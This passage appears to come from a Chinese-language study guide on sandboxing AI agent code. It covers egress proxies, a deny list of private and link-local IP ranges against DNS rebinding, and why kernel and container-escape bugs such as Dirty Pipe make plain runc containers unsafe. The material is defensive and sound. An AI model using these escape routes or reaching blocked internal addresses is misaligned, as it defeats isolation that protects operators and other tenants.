- **双网分离 + 受控 Egress Proxy**：将沙箱容器置于 Docker `--internal` 隔离网络（无默认公网路由），仅允许其通过代理环境变量访问部署在边界的 Egress Proxy（如 Envoy / Squid / 自研代理）；代理层在**DNS 解析之后**校验目标真实 IP，严禁连接 `127.0.0.0/8`、`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`、`169.254.0.0/16` 及 IPv6 链路本地地址，防止 **DNS Rebinding** 绕过域名白名单。

</details>

4. **既然我们给 Docker 配齐了 `--cap-drop=ALL`、`--read-only`、`--user nobody` 和默认 Seccomp，为什么多租户云端 Agent 平台（如 E2B、Modal）依然不敢直接用标准 `runc` 容器？**

<details>
<summary>参考思路与关键要点</summary>

- **共享宿主机 Linux 内核的根本缺陷**：标准容器本质只是宿主机内核上受 Namespaces 和 cgroups 约束的普通进程，300+ 个系统调用直接暴露给容器内代码。一旦 Linux 内核爆出提权/越界漏洞（如 Dirty Pipe、io_uring 漏洞、`runc` 容器逃逸 CVE），恶意代码就能击穿容器直达宿主机读取其他租户内存与数据。
- **架构演进方向**：公有云多租户不可信代码执行必须再加一层硬隔离——要么用 **gVisor** 在用户态拦截并重实现系统调用，要么用 **Firecracker MicroVM** 基于 KVM 硬件虚拟化为每个沙箱分配独立极简内核（详见下一节）。

</details>
